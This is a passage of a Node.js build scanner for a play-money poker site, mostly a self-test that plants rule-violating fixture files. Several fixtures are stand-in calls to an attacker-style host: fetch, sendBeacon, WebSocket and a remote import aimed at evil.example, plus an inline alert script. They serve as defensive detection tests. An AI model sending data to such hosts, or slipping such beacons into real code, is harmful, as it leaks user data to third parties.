    findings.push(...scanDictionary('legal-en', mod.legalEn, rules), ...scanDictionary('legal-ja', mod.legalJa, rules));
  }
  stats.e2e = e2eCounts(files, rules);
  stats.hangulAllowed = [...files.values()].reduce((n, text) => n + rules.hangul_allowed.reduce((k, { text: s }) => k + text.split(s).length - 1, 0), 0);
  return findings;
}

function report(findings) {
  const rules = ['S1', 'S2', 'S3', 'S4', 'S5', 'S6', 'S7', 'S8', 'S9', 'S10', 'S11', 'S12', 'S13', 'S14'];
  for (const r of rules) {
    const list = findings.filter((f) => f.rule === r);
    console.log(`${r}: ${list.length} violation(s)`);
    for (const f of list.slice(0, 5)) console.log(`  ${f.where} @${f.offset}: ${f.snippet}`);
  }
}

/** Scan relaxations, from explicit arguments only (see the header). */
export function scanOptions(argv) {
  return { ko: argv.includes('--ko'), e2e: argv.includes('--e2e') };
}

const CLEAN_DISCLOSURE = "Chips are play money with no cash value and can't be bought, sold or exchanged. This is not gambling.";
const findingsOf = (list, rule) => list.filter((f) => f.rule === rule);

async function selfTest() {
  const rules = loadRules();
  const dir = mkdtempSync(path.join(tmpdir(), 'scan-dist-self-'));
  try {
    const dist = path.join(dir, 'dist');
    const i18n = path.join(dir, 'i18n');
    mkdirSync(path.join(dist, 'assets'), { recursive: true });
    mkdirSync(i18n);
    // Each case must be reported by its rule at its file.
    const cases = [
      ['S1', 'assets/s1.js', 'const label = "Dummy Missions"; navigate("/store");'],
      ['S1', 'assets/s1-fake.js', 'throw new Error(`createFakeClient: unknown scenario ${s}`)'],
      ['S2', 'assets/s2.css', '.bg{background:url(https://www.transparenttextures.com/patterns/carbon.png)}'],
      ['S3', 'assets/s3.js', 'fetch("https://evil.example.com/track")'],
      ['S3', 'assets/s3-lookalike.js', 'fetch("https://checkypoker.pages.dev.evil.example/x");fetch("http://localhost.evil.example/y")'],
      ['S3', 'assets/s3-path.js', 'location.href="https://github.com/Danto7632/checky-poker-evil"'],
      ['S3', 's3-relative.html', '<script src="//cdn.example/x.js"></script>'],
      ['S3', 'assets/s3-relative.css', '.a{background:url(//cdn.example/a.png)}'],
      ['S3', 'assets/s3-jsx.js', 'e("img",{src:"//cdn.example/a.png"})'],
      // R0-L22 (re-review N-2): socket schemes, any letter case, JS-string `//host`, escaped slashes.
      ['S3', 'assets/s3-wss.js', 'const s=new WebSocket("wss://relay.evil.example/room")'],
      ['S3', 'assets/s3-ws-upper.js', 'const s=new WebSocket("WS://relay.evil.example:8080")'],
      ['S3', 'assets/s3-https-upper.js', 'fetch("HTTPS://EVIL.EXAMPLE/track")'],
      ['S3', 'assets/s3-http-mixed.js', "fetch('Http://evil.example/t')"],
      ['S3', 'assets/s3-fetch-relative.js', 'fetch("//evil.example/t")'],
      ['S3', 'assets/s3-import-relative.js', 'const m=()=>import("//evil.example/mod.js")'],
      ['S3', 'assets/s3-beacon-relative.js', "navigator.sendBeacon('//evil.example/b',d)"],
      ['S3', 'assets/s3-src-relative.js', 'i.src="//evil.example/p.gif"'],
      ['S3', 'assets/s3-escaped.js', 'navigator.sendBeacon("https:\\/\\/evil.example/b",d)'],
      ['S3', 'assets/s3-escaped-relative.js', 'fetch("\\/\\/evil.example/t")'],
      ['S4', 'assets/s4.js', 'const name = "\uD55C\uAD6D\uC5B4";'],
      // ...also right next to the allowed sentence (only the sentence itself is allowed), and the ko dictionary's name.
      ['S4', 'assets/s4-near.js', `const n="${rules.hangul_allowed[0].text}",x="\uD55C\uAD6D\uC5B4"`],
      // A legacy screen (app/legacy, D31 P11 "legacy 0") is caught by its marker strings (S1).
      ['S1', 'assets/s1-legacy.js', 'const t="AIPOT";'],
      // S12: a font as a data: URI in CSS.
      ['S12', 'assets/s12.css', '@font-face{font-family:x;src:url(data:font/woff2;base64,AAAA) format("woff2")}'],
      ['S5', 's5.html', '<p>Win $100 today</p>'],
      ['S6', 's6.html', '<p>Buy chips in our store</p>'],
      ['S7', 'assets/s7.js', 'window.__CHECKY_E2E__ = {}'],
      // S8: s8.html -> s8-entry.js (module script) -> s8-dep.js (static import) opens a relay socket before the gate.
      ['S8', 'assets/s8-dep.js', 'export const s=new WebSocket("wss://relay.example")'],
      ['S8', 'assets/s8-entry.js', 'import{s}from"./s8-dep.js";const w=new Worker(new URL("./w.js",import.meta.url))'],
      // S9: app.html -> app chunk lazily imports a table piece the warm-up does not load, and computes a specifier;
      // the practice chunk spawns a Worker script that is not prewarmed.
      ['S9', 'assets/app-AAAAAAAA.js', 'const p=()=>import("./PracticeScreen-BBBBBBBB.js"),s=()=>import("./BetSizer-CCCCCCCC.js"),h=()=>import("./HostScreen-HHHHHHHH.js")'],
      // ...and an `outside` chunk lazily loads its own static import: that chunk is not warm (only preloaded ones are).
      ['S9', 'assets/HostScreen-HHHHHHHH.js', 'import"./Lonely-JJJJJJJJ.js";const l=()=>import("./Lonely-JJJJJJJJ.js")'],
      ['S9', 'assets/app-computed-AAAAAAAA.js', 'const k=n=>import(n)'],
      ['S9', 'assets/PracticeScreen-BBBBBBBB.js', 'import"./app-AAAAAAAA.js";new Worker(new URL("/assets/sound-DDDDDDDD.js",import.meta.url),{type:"module"})'],
      // S3 + _headers: a relay not in connect-src, a wildcard-port host look-alike, a provider path on another host.
      ['S3', 'assets/s3-relay.js', 'const r=["wss://relay.nostrmap.net","wss://relay.not-listed.example"]'],
      ['S3', 'assets/s3-anyport.js', 'fetch("http://localhost.evil.example:11434/api/tags")'],
      // S10: the dirty tree has a _headers (its connect-src drives the S3 cases above) but no _redirects, no _routes.json.
      ['S10', '_redirects', null],
      ['S10', '_routes.json', null],
    ];
    writeFileSync(path.join(dist, 'app.html'), '<script type="module" crossorigin src="/assets/app-AAAAAAAA.js"></script><script type="module" src="/assets/app-computed-AAAAAAAA.js"></script>');
    // S14: the dirty tree has a license file cut short.
    writeFileSync(path.join(dist, LICENSE_FILE), 'react-dom 18.3.1 (MIT)\n');
    // S11: an unbuilt stub, a page in the wrong language with a robots meta, a ko hreflang, an inline script, and a
    // sitemap with an app route. S13: a landing that lazily loads a chunk touching storage.
    writeFileSync(path.join(dist, 'index.html'), '<html lang="en"><!-- checky:static-page --><p>{{land.h1}}</p><script type="module" src="/assets/land-entry.js"></script></html>');
    mkdirSync(path.join(dist, 'ja'), { recursive: true });
    writeFileSync(path.join(dist, 'ja', 'index.html'), '<html lang="en"><meta name="robots" content="noindex"><link rel="alternate" hreflang="ko" href="https://checkypoker.pages.dev/ko/"><script>alert(1)</script></html>');
    writeFileSync(path.join(dist, 'sitemap.xml'), '<urlset><url><loc>https://checkypoker.pages.dev/</loc></url><url><loc>https://checkypoker.pages.dev/app</loc></url></urlset>');
    writeFileSync(path.join(dist, 'assets', 'land-entry.js'), 'const m=()=>import("./land-demo.js")');
    writeFileSync(path.join(dist, 'assets', 'land-demo.js'), 'export const k=()=>sessionStorage.getItem("x")');
    writeFileSync(path.join(dist, 's8.html'), '<script type="module" crossorigin src="/assets/s8-entry.js"></script>');
    for (const [, file, body] of cases) if (body !== null) writeFileSync(path.join(dist, file), body);
    writeFileSync(path.join(dist, 'assets', 'Lonely-JJJJJJJJ.js'), 'export const l=1;');
    writeFileSync(path.join(dist, '_headers'), "/*\n  Content-Security-Policy: default-src 'self'; connect-src 'self' wss://relay.nostrmap.net http://localhost:*\n");
    // S10 also catches a _headers whose CSP is not site-wide (only under another path).
    const noSiteCsp = scanHostingFiles(new Map([['_headers', "/app\n  Content-Security-Policy: connect-src 'self'\n"], ['_redirects', '']])).some((f) => f.rule === 'S10' && f.where === '_headers');
    // ...and a site-wide CSP that repeats connect-src (browsers enforce the first, which lets evil.example through).
    const dupCsp = scanHostingFiles(new Map([['_headers', "/*\n  Content-Security-Policy: connect-src 'self' https://evil.example; Connect-Src 'self' wss://relay.nostrmap.net\n"], ['_redirects', '']])).some((f) => f.rule === 'S10' && /twice/.test(f.snippet));
    // ...and a _routes.json that sends every request through Functions, or is not JSON (reported, never thrown).
    const routesHit = (text) => scanHostingFiles(new Map([['_headers', "/*\n  Content-Security-Policy: connect-src 'self'\n"], ['_redirects', ''], ['_routes.json', text]])).some((f) => f.rule === 'S10' && f.where === '_routes.json');
    const wideRoutes = routesHit('{"version": 1, "include": ["/*"], "exclude": []}') && routesHit('{"version": 1, "include": ["/api/*", "/app"], "exclude": []}') && routesHit('{"version": 1,') && !routesHit('{"version": 1, "include": ["/api/*"], "exclude": []}\n');
    // ...and with the Korea block on (R4-L6 ②): `/*` passes, a half-on build that kept `/api/*` does not.
    const krRoutesHit = (text) => scanHostingFiles(new Map([['_headers', "/*\n  Content-Security-Policy: connect-src 'self'\n"], ['_redirects', ''], ['_routes.json', text]]), true).some((f) => f.rule === 'S10' && f.where === '_routes.json');
    const krRoutes = !krRoutesHit('{"version": 1, "include": ["/*"], "exclude": []}\n') && krRoutesHit('{"version": 1, "include": ["/api/*"], "exclude": []}\n');
    // ...and the local model pair (R2-L9): built on without loopback, built off with loopback, and a flag that cannot be
    // read are findings; off without loopback (the release build) and on with it are not.
    const pairHits = (js, sources) =>
      scanHostingFiles(new Map([['_headers', `/*\n  Content-Security-Policy: connect-src 'self'${sources}\n`], ['_redirects', ''], ['_routes.json', JSON.stringify(routesJsonFor(false))], ['assets/app.js', js]])).length;
    const localPair =
      pairHits('const f={FEATURE_KO:!1,FEATURE_LOCAL_LLM:!0}', '') === 1 &&
      pairHits('const f={FEATURE_KO:!1,FEATURE_LOCAL_LLM:!1}', ' http://localhost:*') === 1 &&
      pairHits('const f={FEATURE_KO:!1,FEATURE_LOCAL_LLM:!1}', ' http://[::1]:*') === 1 &&
      pairHits('const f={FEATURE_KO:!1}', '') === 1 &&
      pairHits('const f={FEATURE_KO:!1,FEATURE_LOCAL_LLM:!1}', ' wss://relay.nostrmap.net') === 0 &&
      pairHits('const f={FEATURE_KO:!1,FEATURE_LOCAL_LLM:!0}', ' http://localhost:* http://127.0.0.1:* http://[::1]:*') === 0;
    // Clean dictionaries plus one dictionary-only violation per text rule.
    writeFileSync(path.join(i18n, 'en.ts'), "export const en = { 'gate.item.chips': \"Chips have no cash value and can't be bought.\", 'x.bad': 'Get 100\u20AC', 'y.bad': 'cash prize' };\n");
    writeFileSync(path.join(i18n, 'ja.ts'), "export const ja = { 'a.ok': '\u904A\u3073\u7528\u30C1\u30C3\u30D7' };\n");
    const findings = await scan({ dist, i18nDir: i18n, rules });
    const missed = cases.filter(([rule, file]) => !findings.some((f) => f.rule === rule && f.where === file)).map(([rule, file]) => `${rule} ${file}`);
    const s11 = findingsOf(findings, 'S11');
    const staticCaught = ['index.html', 'ja/index.html', 'sitemap.xml', 'legal/terms.html', '404.html'].every((f) => s11.some((x) => x.where === f));
    const s14Caught = findings.filter((f) => f.rule === 'S14').length === LICENSE_MARKS.length - 1 && scanLicenseFile(new Map()).length === 1;
    const s13Caught = findings.some((f) => f.rule === 'S13' && f.where === 'assets/land-demo.js');
    const dictCurrency = findings.some((f) => f.rule === 'S5' && f.where === 'en:x.bad');
    const dictWord = findings.some((f) => f.rule === 'S6' && f.where === 'en:y.bad');
    const disclosureAllowed = !findings.some((f) => f.where === 'en:gate.item.chips');
    // R4-L11 (Thomas 5-3 m-1, w5-r4-design-pre §10.5): inflected Latin words, the solver family and full-width or
    // Japanese currency are hits, each sample on its own; the look-alikes the rules must keep passing are not.
    const hitsOf = (text, rule) => scanWords(text, rules, 'self-test').some((f) => f.rule === rule);
    const wordForms = ['Daily quests', 'Leaderboards', 'Win prizes', 'rewarded', 'buying chips', 'Purchased', 'jackpots', 'Visit our stores', 'Solvers', 'Game theory', 'shopping', '\u30BD\u30EB\u30D0\u30FC', '\u30B2\u30FC\u30E0\u7406\u8AD6'].every((t) => hitsOf(t, 'S6'));
    const currencyForms = ['\uFFE51,000', '\uFF045', '\uFFE13', '1,000\u5186', '\uFF11\uFF0C\uFF10\uFF10\uFF10\u5186', '1\u4E07\u5186', '\u5343\u5186', '5 \u30C9\u30EB', '{n}\u5186', '\uFFE5\uFF11\uFF10\uFF10\uFF10'].every((t) => hitsOf(t, 'S5'));
    const lookAlikes = ['Stored only in this browser', 'restore the storage', 'Send a request', 'Questions', '\u30D5\u30EC\u30F3\u30C9\u30EB\u30FC\u30E0', '\u30CF\u30F3\u30C9\u30EB', '\u5186\u5F62', '{chips}\u30C1\u30C3\u30D7', '10,000\u30C1\u30C3\u30D7'].every((t) => scanWords(t, rules, 'self-test').length === 0);
    // The environment never relaxes a scan; only the arguments do.
    const saved = { ko: process.env.VITE_FEATURE_KO, e2e: process.env.VITE_E2E };
    process.env.VITE_FEATURE_KO = 'true';
    process.env.VITE_E2E = 'true';
    const strictByDefault = JSON.stringify(scanOptions([])) === '{"ko":false,"e2e":false}' && JSON.stringify(scanOptions(['--ko', '--e2e'])) === '{"ko":true,"e2e":true}';
    for (const [k, v] of [['VITE_FEATURE_KO', saved.ko], ['VITE_E2E', saved.e2e]]) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
    // A clean tree must pass with zero findings: allowed origins and paths, a module entry whose Worker lives in a
    // dynamically imported chunk. New directories: Node caches ES modules by URL, so rewriting en.ts in place would
    // re-scan the dirty dictionary.
    const cleanDist = path.join(dir, 'clean-dist');
    const cleanI18n = path.join(dir, 'clean-i18n');
    mkdirSync(path.join(cleanDist, 'assets'), { recursive: true });
    mkdirSync(cleanI18n);
    // Static pages as the generator writes them: language, no stub marker, the landing h1, the disclosure sentence (the
    // dictionary's land.footer.disclosure — allowed in HTML because it is a G-2 key's value), a robots meta on 404 only.
    const page = (lang, body) => `<!doctype html><html lang="${lang}"><head><title>t</title></head><body>${body}</body></html>`;
    writeFileSync(path.join(cleanDist, 'index.html'), page('en', `<h1>Hello</h1><p>${CLEAN_DISCLOSURE}</p><a href="https://github.com/Danto7632/checky-poker">x</a><a href="https://checkypoker.pages.dev/app">y</a><link rel="alternate" hreflang="ja" href="https://checkypoker.pages.dev/ja/"><script type="module" src="/assets/land.js"></script>`));
    // The landing's own late demo chunk: no storage, key or P2P code (S13). The pre-gate sample (S8) has its own page.
    writeFileSync(path.join(cleanDist, 'assets', 'land.js'), 'const d=()=>import("./land-demo.js")');
    writeFileSync(path.join(cleanDist, 'assets', 'land-demo.js'), 'export const demo=()=>fetch("/demo/en.txt")');
    writeFileSync(path.join(cleanDist, 'shell.html'), '<script type="module" src="/assets/entry.js"></script>');
    for (const f of ['ja/index.html', 'legal/terms.html', 'legal/privacy.html', 'ja/legal/terms.html', 'ja/legal/privacy.html', '404.html']) {
      mkdirSync(path.dirname(path.join(cleanDist, f)), { recursive: true });
      const lang = f.startsWith('ja/') ? 'ja' : 'en';
      writeFileSync(path.join(cleanDist, f), page(lang, `${f === '404.html' ? '<meta name="robots" content="noindex">' : ''}<h1>${f === 'ja/index.html' ? '\u3053\u3093\u306B\u3061\u306F' : 'x'}</h1>`));
    }
    writeFileSync(path.join(cleanDist, 'sitemap.xml'), '<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"><url><loc>https://checkypoker.pages.dev/</loc></url><url><loc>https://checkypoker.pages.dev/ja/</loc></url></urlset>');
    writeFileSync(path.join(cleanDist, 'assets', 'entry.js'), 'import{a}from"./shared.js";const g=()=>import("./game.js");fetch("https://reactjs.org/docs/error-decoder.html?invariant=1")');
    writeFileSync(path.join(cleanDist, 'assets', 'shared.js'), 'export const a=1;const u=new URL("x","http://localhost")');
    // Strings that look URL-ish but are not external references: bare "//" (URL parsing), an allowed origin in upper
    // case and escaped, a root-relative path. The socket opens on a computed URL (2-x relay), not a literal.
    writeFileSync(path.join(cleanDist, 'assets', 'game.js'), 'new Worker(new URL("./w.js",import.meta.url));new WebSocket(relayUrl);u.startsWith("//")||u.split("//");const h="HTTPS://CHECKYPOKER.PAGES.DEV/app",e="https:\\/\\/checkypoker.pages.dev\\/join",r="/assets/x.js"');
    // Hosting files: S3 allows exactly the connect-src hosts (a relay with a path, a loopback port) and S10 passes.
    writeFileSync(path.join(cleanDist, '_headers'), "# comment\n/*\n  Content-Security-Policy: default-src 'self'; connect-src 'self' wss://relay.nostrmap.net wss://broker.emqx.io:8084 http://localhost:*\n  X-Robots-Tag: noindex\n/assets/*\n  Cache-Control: public, max-age=31536000, immutable\n");
    writeFileSync(path.join(cleanDist, '_redirects'), '/join  /app  200\n');
    // Addresses in the license texts are no S3 finding.
    writeFileSync(path.join(cleanDist, LICENSE_FILE), `${LICENSE_MARKS.join('\n')}\nhttps://scripts.sil.org/OFL\n`);
    writeFileSync(path.join(cleanDist, '_routes.json'), '{"version": 1, "include": ["/api/*"], "exclude": []}\n');
    writeFileSync(path.join(cleanDist, 'assets', 'net.js'), 'const r=["wss://relay.nostrmap.net","wss://broker.emqx.io:8084/mqtt"];fetch("http://localhost:11434/api/tags")');
    writeFileSync(path.join(cleanI18n, 'en.ts'), `export const en = { 'a': 'Pot 1,200', 'land.h1': 'Hello', 'land.footer.disclosure': ${JSON.stringify(CLEAN_DISCLOSURE)} };\n`);
    writeFileSync(path.join(cleanI18n, 'ja.ts'), "export const ja = { 'a': '\u30dd\u30c3\u30c8 1,200', 'land.h1': '\u3053\u3093\u306B\u3061\u306F' };\n");
    // The one allowed Korean sentence, as the gate chunk carries it.
    writeFileSync(path.join(cleanDist, 'assets', 'gate.js'), `const k=${JSON.stringify(rules.hangul_allowed[0].text)}`);
    // The practice flow as the real build emits it: app.html -> app chunk -> lazy PracticeScreen, game-services and
    // the ko stub; game-services spawns the two prewarmed Workers. KeysSection is a static import of PracticeScreen and
    // a lazy one of the app chunk (S-01): warm, so no finding and no `outside` entry needed. KeyCard is two static steps
    // away (PracticeScreen -> KeysSection -> KeyCard) and also lazy from the app: warm through the closure, not only the
    // first step (re-review m-10 W2).
    writeFileSync(path.join(cleanDist, 'app.html'), '<meta name="robots" content="noindex"><script type="module" crossorigin src="/assets/app-AAAAAAAA.js"></script>');
    // react-router's framework-mode loader, minified as the real build emits it: listed in computed_imports.
    // Its flags literal says the local model is on, as the loopback source in this _headers requires (S10, R2-L9).
    writeFileSync(path.join(cleanDist, 'assets', 'app-AAAAAAAA.js'), 'const f={FEATURE_LOCAL_LLM:!0},p=()=>import("./PracticeScreen-BBBBBBBB.js"),g=()=>import("./game-services-CCCCCCCC.js"),k=()=>import("./_checky-i18n-off-DDDDDDDD.js"),s=()=>import("./KeysSection-GGGGGGGG.js"),c=()=>import("./KeyCard-KKKKKKKK.js");async function X(n,r){try{let i=await import(n.module);return i}catch(i){return console.error(`Error loading route module \\`${n.module}\\`, reloading page...`)}}');
    writeFileSync(path.join(cleanDist, 'assets', 'PracticeScreen-BBBBBBBB.js'), 'import{a}from"./app-AAAAAAAA.js";import"./KeysSection-GGGGGGGG.js";');
    writeFileSync(path.join(cleanDist, 'assets', 'KeysSection-GGGGGGGG.js'), 'import"./KeyCard-KKKKKKKK.js";export const K=1;');
    writeFileSync(path.join(cleanDist, 'assets', 'KeyCard-KKKKKKKK.js'), 'export const C=1;');
    writeFileSync(path.join(cleanDist, 'assets', 'game-services-CCCCCCCC.js'), 'import"./app-AAAAAAAA.js";new Worker(new URL("/assets/worker-EEEEEEEE.js",import.meta.url),{type:"module"});new Worker(new URL("/assets/metrics.worker-FFFFFFFF.js",import.meta.url))');
    writeFileSync(path.join(cleanDist, 'assets', '_checky-i18n-off-DDDDDDDD.js'), 'export const ko={};');
    writeFileSync(path.join(cleanDist, 'assets', 'worker-EEEEEEEE.js'), 'self.onmessage=()=>{}');
    writeFileSync(path.join(cleanDist, 'assets', 'metrics.worker-FFFFFFFF.js'), 'self.onmessage=()=>{}');
    // The key screens' links are allowed through external-links.ts only (3-3): the clean tree carries one.
    writeFileSync(path.join(cleanDist, 'assets', 'keys.js'), 'const k={openai:"https://platform.openai.com/api-keys"}');
    const realLinks = await loadExternalLinks();
    const clean = await scan({ dist: cleanDist, i18nDir: cleanI18n, rules, links: realLinks });
    const linkNeedsList = (await scan({ dist: cleanDist, i18nDir: cleanI18n, rules })).some((f) => f.rule === 'S3' && f.where === 'assets/keys.js');
    const linksFromFile = realLinks.some((l) => l.prefix === 'https://platform.openai.com/api-keys') && realLinks.some((l) => l.prefix === 'https://docs.ollama.com/faq');
    // A stale preload entry (no reachable chunk by that name) is reported at the entry.
    const staleFlow = { ...rules.practice_flow, preloaded: [...rules.practice_flow.preloaded, { chunk: 'gone', how: 'self-test' }] };
    const cleanFiles = new Map(walk(cleanDist).map((file) => [path.relative(cleanDist, file).split(path.sep).join('/'), readFileSync(file, 'utf8')]));
    const staleCaught = scanPracticeFlow(cleanFiles, staleFlow).some((f) => f.rule === 'S9' && f.where === 'app.html');
    // S7 pair: an --e2e scan of a tree without the markers is a finding; with them it is not.
    const presenceMissing = scanE2EPresence(new Map([['a.js', 'window.__CHECKY_E2E__']]), rules).length === 2;
    const presenceFound = scanE2EPresence(new Map([['a.js', 'window.__CHECKY_E2E__;"checky-dev-tap";__CHECKY_E2E_TAP__']]), rules).length === 0;
    // The legal copy is scanned like the dictionaries.
    const legal = path.join(dir, 'legal-copy.ts');
    writeFileSync(legal, "export const legalEn = { 'x': 'Win a prize' };\nexport const legalJa = { 'x': '\u8CDE\u91D1' };\n");
    const legalScanned = (await scan({ dist, i18nDir: i18n, rules, legalCopy: legal })).filter((f) => f.where.startsWith('legal-')).length === 2;
    const ok =
      missed.length === 0 && noSiteCsp && dupCsp && wideRoutes && krRoutes && localPair && dictCurrency && dictWord && disclosureAllowed && wordForms && currencyForms && lookAlikes && strictByDefault && staleCaught && linkNeedsList && linksFromFile &&
      staticCaught && s13Caught && s14Caught && presenceMissing && presenceFound && legalScanned && clean.length === 0;
    console.log(`self-test: cases caught ${cases.length - missed.length}/${cases.length} (S1-S12)${missed.length ? ` (missed ${missed.join(', ')})` : ''}; S10 non-site CSP ${noSiteCsp}, repeated directive ${dupCsp}, wide or malformed _routes.json ${wideRoutes}, Korea block on = /* ${krRoutes}, local model flag vs loopback ${localPair}; dictionary S5 ${dictCurrency}, S6 ${dictWord}; disclosure key allowed ${disclosureAllowed}; R4-L11 word forms ${wordForms}, currency forms ${currencyForms}, look-alikes pass ${lookAlikes}; env does not relax ${strictByDefault}; stale preload entry caught ${staleCaught}; key link needs external-links.ts ${linkNeedsList}, read from the file ${linksFromFile}; S11 static pages ${staticCaught}; S13 landing chunk ${s13Caught}; S14 license file cut short or missing ${s14Caught}; S7 --e2e pair missing ${presenceMissing}, present ${presenceFound}; legal copy scanned ${legalScanned}; clean sample findings ${clean.length}`);
    for (const f of clean) console.log(`  clean finding ${f.rule} ${f.where}: ${f.snippet}`);
    console.log(ok ? 'self-test: PASS' : 'self-test: FAIL');
    return ok ? 0 : 1;
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

async function main() {
  if (process.argv.includes('--self-test')) process.exit(await selfTest());
  const dist = path.join(FRONTEND, 'dist');
  const stats = {};
  const opts = scanOptions(process.argv.slice(2));
  const krBlock = await loadKrBlock();
  const findings = await scan({ dist, i18nDir: path.join(FRONTEND, 'src', 'app', 'i18n'), legalCopy: LEGAL_COPY, links: await loadExternalLinks(), krBlock, stats, ...opts });
  report(findings);
  console.log(`E2E marker counts (${opts.e2e ? '--e2e build: each pair marker must be >= 1' : 'release build: each must be 0'}): ${JSON.stringify(stats.e2e)}`);
  console.log(`allowed Korean sentence (D31 P4) occurrences: ${stats.hangulAllowed}`);
  console.log(`Korea block (functions/_middleware.ts KR_BLOCK): ${krBlock ? 'on — _routes.json must be /*' : 'off — _routes.json must be /api/*'}`);
  console.log(findings.length === 0 ? 'scan-dist: OK (0 violations)' : `scan-dist: FAIL (${findings.length} violations)`);
  process.exit(findings.length === 0 ? 0 : 1);
}

if (process.argv[1] && path.resolve(process.argv[1]) === fileURLToPath(import.meta.url)) await main();
